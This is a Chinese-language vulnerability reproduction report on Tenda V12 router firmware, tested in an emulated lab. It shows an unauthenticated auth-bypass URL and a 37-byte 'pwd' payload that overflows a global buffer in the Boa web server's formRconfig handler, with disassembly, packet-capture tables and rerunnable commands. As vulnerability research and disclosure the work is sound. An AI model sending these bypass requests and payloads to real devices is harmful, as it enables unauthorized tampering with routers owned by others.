# VULN-v12-sweep2-formrconfig-pwd —— Tenda V12 V56.1.1.11 `/boaform/formRconfig` `pwd` 参数全局缓冲区溢出（写穿 `g_login_username`，可观察状态改变）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Tenda V12，固件 V56.1.1.11（`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`；MIPS32 大端 /
  uClibc 0.9.33；镜像 digest `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`）
- 发现来源：本轮用户要求「深入挖掘超危与高危，直到找不到为止」（切片 2 内存破坏类穷尽扫，
  本报告是其第 5 个新 PASS，也是该扫描的收尾线索）。非单 CVE 种子流程，未做 NVD 扩展。
- 漏洞组件：厂商 `boa`（Boa/0.93.15，`/bin/boa`，**未改动**）的 `formRconfig`（boa `0x49d988`，
  URL `/boaform/formRconfig`）
- 触发：未授权 `POST /boaform/adminX/boaform/admin/formRconfig`（使用
  `REPORT-VULN-v12-misc-authbypass.md` 的 `auth_authorize` 前缀边界缺陷）带
  `yes=1&writable=0&portFlag=0&uid=u&pwd=<37 字节>`；普通路径 `/boaform/formRconfig` 未登录时
  被 Boa 302 到 `/admin/login.asp`（对照 A）
- 静态根因：`boaGetVar` 取到 `uid` / `pwd` 后**无长度校验**（仅查首字节非零，0x49dc3c /
  0x49dc4c），随后 `strcpy(g_rUserName, uid)`（0x49dcd0）与 `strcpy(g_rUserPass, pwd)`
  （0x49dcec）写入两个 31 字节的 .bss 全局。`boaAddUser`（0x42424c）在本固件里是**只返回 0
  的空桩**，所以 `beqz`（0x49dc84）恒落 0x49dcc0 的 `strcpy` 分支——没有任何长度上限或成功前提。
- .bss 邻接（符号表 `work/boa_syms.txt`）：
  `g_rUserPass@0x530ff4(31)` → 1 字节对齐位 `0x531013` → `g_login_username@0x531014(31)` →
  `g_rUserName@0x531034(31)` → `en_cipherstream@0x531054(2049)` → `tmpEntry@0x531858(556)` →
  `_end@0x531a84`。`pwd` 偏移 32 正好落在 `g_login_username[0]`（0x530ff4+32 = 0x531014），
  37 字节的 `pwd = "A"*32 + "PWNED"` 把相邻全局 `g_login_username` 改写成 `PWNED`。
- 可观察状态改变（对照 → 触发）：
  - 对照 A：未授权 `POST /boaform/formRconfig`（同 37 字节 payload）→ `302` `/admin/login.asp`
    （handler 未执行）；未授权 `GET /admin/user-password.asp` → `302`
  - 对照 B（边界）：绕过路径 + `pwd=31 字节`（全部落在 `g_rUserPass` 内，NUL 进入对齐位
    0x531013）→ `301`，`/admin/user-password.asp` 的 `Login User` 仍是 `admin`
  - 触发：绕过路径 + `pwd=37 字节`（`"A"*32 + "PWNED"`）→ `301`，
    `GET /admin/user-password.asp` 的 `Login User` 显示 **`PWNED`**（原为 `admin`），Boa 存活
  - 页面上的该值来自 `getInfo("login-user")`（0x47bfc8 `strcmp(arg,"login-user")` →
    0x47bff8 `boaWrite("%s", g_login_username)`），即被写穿的 `g_login_username` 全局。
- 证据（本目录）：
  - `evidence/VULN-v12-sweep2-formrconfig-pwd.pcap` —— 156 帧真实抓包（53,912 字节，sha256
    `add3206bfaf65de3a0af239053c24c9a663aeeaccb7b0c355b641acf346363b8`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-v12-sweep2-formrconfig-pwd.py` —— 可独立运行的 PoC，6 项 check 全 PASS，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告 —— 静态反汇编、.bss 邻接、pcap 逐流摘要、对照与边界

## 2. 前置条件与边界

- 需要：能访问设备管理口 TCP 80（Boa 的 `/boaform/` 接口）。
- **触发请求不需要管理员会话**：`formRconfig` 自身没有认证检查。普通路径 `/boaform/formRconfig`
  未登录被 Boa 的 Auth 网关 302 到 `/admin/login.asp`（对照 A），但 `auth_authorize` 前缀边界缺陷
  （`REPORT-VULN-v12-misc-authbypass.md`）让 `/boaform/adminX/boaform/admin/formRconfig` 在无会话
  状态下执行 handler。
- 字段条件：`yes` 首字节非零（0x49da80 `beqz` 分支），`uid` 与 `pwd` 首字节非零（0x49dc3c /
  0x49dc4c 否则跳 0x49dd30 跳过）。
- 溢出类型：**全局（BSS）缓冲区溢出**，不是栈溢出。两个 `strcpy` 目的分别是
  `g_rUserName@0x531034`（31 B，源 `uid`）与 `g_rUserPass@0x530ff4`（31 B，源 `pwd`），无长度
  上限。`uid` 写穿的方向是 `en_cipherstream@0x531054`（`uid` 偏移 32）；本报告演示的是 `pwd`
  写穿 `g_login_username@0x531014`。
- 观察用的登录：`/admin/user-password.asp` 是 ASP 页，只有已登录会话才返回 200（按源 IP 追踪，
  无 cookie）。PoC 用实验镜像的默认凭据 `admin`/`admin` 登录**仅为了读取该页**；触发请求本身走的
  是未授权绕过路径。日志与抓包中可见 `POST /boaform/admin/formLogin`（`save=Login&username=admin
  &password=admin`，301）。
- 实测长度（同一镜像，`pwd`）：31 / 64 / 128 / 256 / 1024 / 4096 / 65536 字节均 `301`、Boa 存活；
  `uid` 30000 / 60000 / 100000 字节亦存活。**未观测到崩溃**。
- 证据强度边界（如实）：
  - 本报告证明的是**全局内存破坏 → 相邻全局被改写 → 可观察状态改变**（`login-user` 显示值），
    不是崩溃/DoS，也不声称 RCE、控制流劫持或认证绕过。
  - 写穿值仅控制到相邻全局（`g_login_username` 31 字节）；其它被覆盖全局（`en_cipherstream` 等）
    的可观察效果未逐一定位。
  - 未测真机固件（仅 qemu-mips-static + chroot 镜像）。

## 3. 复现环境

- 镜像 digest：`docker image inspect --format '{{.Id}}'` →
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`
  （镜像名按脱敏约定不写前缀，`docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56.1.1.11$'`
  自发现）。
- 启动：`docker run -itdP --name v12b <image>`（`-P` 随机宿主端口，`docker port v12b 80/tcp`
  现查；无额外权限）。就绪约 1–2 秒（`HEALTHCHECK` 打 `/admin/login.asp`）。
  **注意**：`docker restart v12b` 之后 `-P` 的宿主端口会**变化**（本轮实测 57037 → 57038），
  每次重启后必须重新 `docker port v12b 80/tcp` 取端口。
- 与真实设备的差异（均为仿真垫片，厂商 `boa` 原样未改）：
  1. 厂商 MIPS32 二进制经 `qemu-mips-static` + `chroot /v12root` 运行。
  2. `/bin/configd` 打了 `mib_init()` 强制成功的补丁；MIB 播种默认凭据 `admin`/`admin`（本漏洞
     的**观察步骤**用到这条默认凭据；触发不依赖）。
  3. 厂商 `boa` 未改动；本漏洞不依赖任何配置改动。
- 状态注意：本漏洞改写的 `g_login_username` 是**进程内全局**，触发后持续到 Boa 重启；同一容器
  复跑前建议 `docker restart v12b`（本报告 PoC 的第 3 步 `formLogin` 会把 `g_login_username`
  重置为 `admin`，因此也能在已污染的容器上重跑；但第 1 步的「未授权」前提要求源 IP 未登录，
  容器重启最稳妥）。

## 4. 复现步骤（可重跑）

```bash
# 0) 起环境
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker run -itdP --name v12b "$IMG"
PORT=$(docker port v12b 80/tcp | sed 's/.*://')
#    等 /admin/login.asp 200（约 1–2 秒）

# 1) 抓包（macOS 手工流程；状态在 ~/.cache/vuln-repro-capture/<ID>）
bash $KIT/scripts/capture-pcap.sh start VULN-v12-sweep2-formrconfig-pwd --port $PORT --iface lo0 --max-secs 10
#    记下 STARTED 行的 nonce（本报告为 RV-a07c51628120c6cbfd4636d8）

# 2) 跑 PoC（REPRO_NONCE 带进每个请求的 X-Repro-Nonce 头）
REPRO_NONCE=<nonce> python3 poc/vuln-v12-sweep2-formrconfig-pwd.py --target "http://127.0.0.1:$PORT"
#    → 6 项 check 全 PASS，末行 REPRO_VERDICT: PASS ...

# 3) 停包并归档
bash $KIT/scripts/capture-pcap.sh stop VULN-v12-sweep2-formrconfig-pwd --summary
bash $KIT/scripts/capture-pcap.sh archive VULN-v12-sweep2-formrconfig-pwd \
     evidence/VULN-v12-sweep2-formrconfig-pwd.pcap      # 与其它写者串行化（withlock）
bash $KIT/scripts/capture-pcap.sh discard VULN-v12-sweep2-formrconfig-pwd

# 4) 重启容器取新端口（恢复到未登录/未改写状态）
docker restart v12b
PORT=$(docker port v12b 80/tcp | sed 's/.*://')
#    等 /admin/login.asp 200

# 5) 动态验证 + 写回 MANIFEST（withlock 包住）
python3 coordination/withlock.py bash $KIT/scripts/repro-verify.sh \
     poc/vuln-v12-sweep2-formrconfig-pwd.py --target "http://127.0.0.1:$PORT" \
     --cve VULN-v12-sweep2-formrconfig-pwd --nonce <nonce> \
     --report REPORT-VULN-v12-sweep2-formrconfig-pwd.md --update-manifest
#    → REPRO_VERIFY: PASS

# 6) 写报告后跑 delivery-check.sh
```

## 5. 判定依据（证据）

### 5.1 静态根因（厂商 `/bin/boa`，未改动；sha256 `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`）

`formRconfig`（`0x49d988`，帧 `0xf0`）关键指令（完整反汇编见
`agents/v12cmdi2/rconfig_full.dis`）：

```
0x49d9bc  -> 0x4fcbb4 'yes'       ; boaGetVar(req,"yes") -> 0x50($fp)
0x49da80  beqz  $t8, 0x49df0c     ; yes[0]==0 走另一分支
0x49da90  -> 0x4fcbb8 'writable'  ; boaGetVar -> g_remoteUpdate (sh)
0x49dae8  -> 0x4fcbc4 'portFlag'  ; boaGetVar -> g_remoteAccessPort
0x49dbe4  -> 0x4fcbd0 'uid'       ; boaGetVar(req,"uid") -> 0x58($fp)
0x49dc10  -> 0x4fcbd4 'pwd'       ; boaGetVar(req,"pwd") -> 0x5c($fp)
0x49dc38  lb    $t8,($t8)
0x49dc3c  beqz  $t8, 0x49dd30     ; uid[0]==0 跳过
0x49dc48  lb    $t8,($t8)
0x49dc4c  beqz  $t8, 0x49dd30     ; pwd[0]==0 跳过
0x49dc58  lw    $a0, 0x58($fp)    ; uid
0x49dc5c  lw    $a1, 0x5c($fp)    ; pwd
0x49dc64  -> 0x4fb304 'administrators'
0x49dc74  jalr  boaAddUser(uid, pwd, "administrators", 0, 0)
0x49dc80  move  $t8, $v0
0x49dc84  beqz  $t8, 0x49dcc0     ; boaAddUser 返回 0 -> 恒跳 0x49dcc0
0x49dc8c  error("fmmgmt.c", 0x1b51, 2, "ERROR: Unable to add user account.") ; 死代码
0x49dcc0  lw    $a0, GOT->g_rUserName
0x49dcc4  lw    $a1, 0x58($fp)    ; uid
0x49dcd0  jalr  strcpy            ; strcpy(g_rUserName, uid)  无界
0x49dcdc  lw    $a0, GOT->g_rUserPass
0x49dce0  lw    $a1, 0x5c($fp)    ; pwd
0x49dcec  jalr  strcpy            ; strcpy(g_rUserPass, pwd)  无界
```

`boaAddUser`（0x42424c）本身是一段**空桩**（不访问任何全局、无调用，只把返回值置 0）：

```
0x42424c  addiu  $sp, $sp, -0x18
...
0x424258  sw     $a0, 0x18($fp)      ; 五个入参仅落栈
0x42425c  sw     $a1, 0x1c($fp)
0x424260  sw     $a2, 0x20($fp)
0x424264  move   $v0, $a3
0x424268  lw     $t8, 0x28($fp)
0x42426c  sh     $v0, 0x24($fp)
0x424270  sh     $t8, 8($fp)
0x424274  move   $t8, $zero
0x424278  move   $v0, $t8            ; return 0
0x42427c  move   $sp, $fp
0x424284  addiu  $sp, $sp, 0x18
0x424288  jr     $ra
```

因此只要 `uid` 与 `pwd` 都非空，两个 `strcpy` **必然**执行，没有任何长度上限，也没有「add 失败
就中止」的保护（该分支永不成立）。

### 5.2 .bss 邻接布局（`work/boa_syms.txt`，按地址排序）

| 地址 | 大小 | 符号 |
|---|---|---|
| 0x530fe8 | 12 | `status` |
| 0x530ff4 | 31 | `g_rUserPass`（`pwd` 的 strcpy 目的） |
| 0x531013 | (1) | 对齐位（无符号） |
| 0x531014 | 31 | `g_login_username`（`getInfo("login-user")` 的输出源） |
| 0x531034 | 31 | `g_rUserName`（`uid` 的 strcpy 目的） |
| 0x531054 | 2049 | `en_cipherstream`（`rc4_encrypt` 的流状态） |
| 0x531858 | 556 | `tmpEntry` |
| 0x531a84 | 0 | `_end` |

偏移换算：
- `pwd` 偏移 0..30 → `g_rUserPass[0..30]`；偏移 31 → 对齐位 `0x531013`；**偏移 32 →
  `g_login_username[0]`**（0x531014）；偏移 32..62 → `g_login_username`；偏移 64 起 →
  `g_rUserName`。
- `uid` 偏移 0..30 → `g_rUserName[0..30]`；偏移 32 起 → `en_cipherstream[0]`（0x531054）。
- 后置语句把 `g_rexpire@0x52d784` 设为 `time()+0x4b0`、`g_rSessionStart@0x52d780` 清 0
  （0x49dd18 / 0x49dd24），这两处距溢出区 0x4b000+ 字节，不受影响。

`g_login_username` 的读点（证明可观察）：
- `getInfo`（0x47be6c）：0x47bfc8 `strcmp(arg, "login-user")`（字符串 `0x4f5380`）相等 →
  0x47bff8 `boaWrite("%s", g_login_username)`；
- 页面 `/admin/user-password.asp` 用 `<% getInfo("login-user"); %>` 渲染该值；
- `formLogin`（0x49eb54）用 `strncpy(g_login_username, username, 0x1f)` 写入该全局（这也是为什么
  登录后基线显示的是用户名 `admin`）。

### 5.3 PCAP

- 文件：`evidence/VULN-v12-sweep2-formrconfig-pwd.pcap`
- 帧数：156，字节数：53,912
- sha256：`add3206bfaf65de3a0af239053c24c9a663aeeaccb7b0c355b641acf346363b8`
- 本次运行 nonce：`RV-a07c51628120c6cbfd4636d8`（MANIFEST `nonce` 字段；pcap 原始字节中出现
  **13 次**——每个请求的 `X-Repro-Nonce` 头，等于本次 13 个请求，证明抓包来自本次 PoC 运行）
- 共 13 条 HTTP 请求 / 13 条响应：

| 帧 | 请求 | 响应帧 | 响应码 | 说明 |
|---|---|---|---|---|
| 5 | GET `/admin/login.asp` | 9 | 200 | 基线：Boa 在线 |
| 17 | GET `/easySet.html` | 21 | 302 | setup：未授权（`Location: /admin/login.asp`） |
| 29 | POST `/boaform/formRconfig`（`pwd`=37B，CL 75） | 33 | 302 | **对照 A**：普通路径被拦，handler 不执行 |
| 41 | GET `/admin/user-password.asp` | 45 | 302 | 对照 A 后仍为未授权 |
| 53 | POST `/boaform/admin/formLogin`（`save=Login&username=admin&password=admin`，CL 40） | 57 | 301 | 用默认凭据登录（**仅为读页面**） |
| 65 | GET `/admin/user-password.asp` | 69 | 200 | `Login User` = `admin`（基线） |
| 77 | POST `/boaform/adminX/boaform/admin/formRconfig`（`pwd`=31B，CL 69） | 81 | 301 | **对照 B**：边界长度，`Login User` 仍 `admin` |
| 89 | GET `/admin/user-password.asp` | 93 | 200 | `Login User` = `admin`（未变） |
| 101 | GET `/admin/login.asp` | 105 | 200 | 存活探测 |
| 113 | POST `/boaform/adminX/boaform/admin/formRconfig`（`pwd`=37B，CL 75） | 117 | 301 | **触发**：偏移 32 写 `g_login_username` |
| 125 | GET `/admin/user-password.asp` | 129 | 200 | `Login User` = **`PWNED`**（状态改变） |
| 137 | GET `/admin/login.asp` | 141 | 200 | 存活探测 |
| 149 | GET `/admin/login.asp` | 153 | 200 | 存活探测（Boa 存活，无崩溃） |

请求体实测（pcap 原文，frame 77 与 113）：
- frame 77：`yes=1&writable=0&portFlag=0&uid=u&pwd=` + 31×`A`（CL 69）
- frame 113：`yes=1&writable=0&portFlag=0&uid=u&pwd=` + 32×`A` + `PWNED`（CL 75）
- frame 29（对照 A 的未授权直连）用的是与 frame 113 相同的 37 字节 payload，但响应 302、
  未执行 handler。

### 5.4 关键响应

- 基线页面（frame 69 响应体，3127 字节）：
  `Login User:` 单元格渲染为 `<font size=2>admin`（正则
  `Login User:.*?<font size=2>([^<]*)<` 取到 `admin`）。
- 对照 B 后（frame 93，同一 3127 字节页面）：仍为 `admin`。
- 触发后（frame 129，同一页面）：同一字段渲染为 `<font size=2>PWNED`。
- 触发响应（frame 113→117）：`HTTP/1.0 301 Moved Permanently`（handler 末尾
  `boaRedirect(submit-url)`），随后 frame 137/149 存活探测均 200，Boa 未崩溃。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | GET `/admin/login.asp` | 200 | 200（frame 9） |
| setup | GET `/easySet.html` | 302 login | 302 `/admin/login.asp`（frame 21） |
| 对照 A | 未授权 POST `/boaform/formRconfig`，pwd 37B | 302 login，handler 不执行 | 302（frame 33）；页面 302（frame 45） |
| 登录 | POST `/boaform/admin/formLogin` admin/admin | 301 | 301（frame 57）；页面值 `admin`（frame 69） |
| 对照 B | 绕过路径 POST，pwd 31B | 301，页面值不变 | 301（frame 81）；仍 `admin`（frame 93）；存活 200（frame 105） |
| **触发** | 绕过路径 POST，pwd 37B（`A`×32+`PWNED`） | 301，页面 `Login User` 变为 `PWNED`，Boa 存活 | 301（frame 117）；`PWNED`（frame 129）；存活 200（frame 141/153） |
| 复现 | `repro-verify.sh` 重跑 | REPRO_VERIFY: PASS | （见 MANIFEST `verdict`/`verified_at`） |

判定标准：对照 A 被拦且 handler 不执行；边界对照（31B）不改页面值；触发（37B）后
`/admin/user-password.asp` 的 `Login User` 从 `admin` 变为 `PWNED` → PASS。
PASS 依据是**相邻全局被写穿 → 可观察状态改变**，不是崩溃。

## 7. 没测 / 未成功的部分（如实边界）

- 只证明到**全局内存破坏 → 相邻全局 `g_login_username` 被改写 → 可观察状态改变**。未构造可控
  写目标 / ROP，不声称 RCE 或控制流劫持。
- **未证明 DoS**：同一镜像下 `pwd` 长度 31 / 64 / 128 / 256 / 1024 / 4096 / 65536 字节均返回
  301、Boa 存活；`uid` 30000 / 60000 / 100000 字节亦存活。没有找到崩溃阈值。
- `uid` 方向的写穿（→ `en_cipherstream@0x531054`，2 KB 流状态 + 其后 `tmpEntry@0x531858`）在
  100 KB 长度下未观测到可观察影响或崩溃；`en_cipherstream` 被覆盖后的行为未逐一分析（关注它
  的只有 `rc4_encrypt` 0x49e4d0，该 handler 流中未见再调用）。
- 覆盖 `g_login_username` 之后的其它语义影响（例如 `checkWrite` 0x47fc48 对 `g_login_username`
  与 `suName` 的 `strcmp`）未进一步定位可利用性；本报告只到「页面显示值改变」。
- 触发请求本身返回 301（handler 正常返回）；无崩溃现象。
- 未验证真实硬件固件（仅实验镜像 qemu-mips-static + chroot）。
- 未逐一枚举绕过路径的其它同义写法（只用了 `adminX` 这一种，已在 authbypass 报告中记录）。

## 8. 参考

- 同目录 `REPORT-VULN-v12-misc-authbypass.md`（未授权可达前置：`auth_authorize` `0x42122c`，
  `handleForm` `strstr(path, "/boaform/admin/")` `0x42343c`）
- 同目录 `REPORT-VULN-v12-sweep2-formpptp-server.md`（栈溢出，本线第 1 个 PASS）
- 同目录 `REPORT-VULN-v12-sweep2-formurl-urlfqdn.md`（栈溢出，本线第 2 个 PASS）
- 同目录 `REPORT-VULN-v12-sweep2-formsetvpn-server.md`（栈溢出，本线第 3 个 PASS）
- 同目录 `REPORT-VULN-v12-sweep2-formwanredirect-if.md`（全局溢出，本线第 4 个 PASS）
- 厂商固件：`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`；`boa` sha256
  `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`
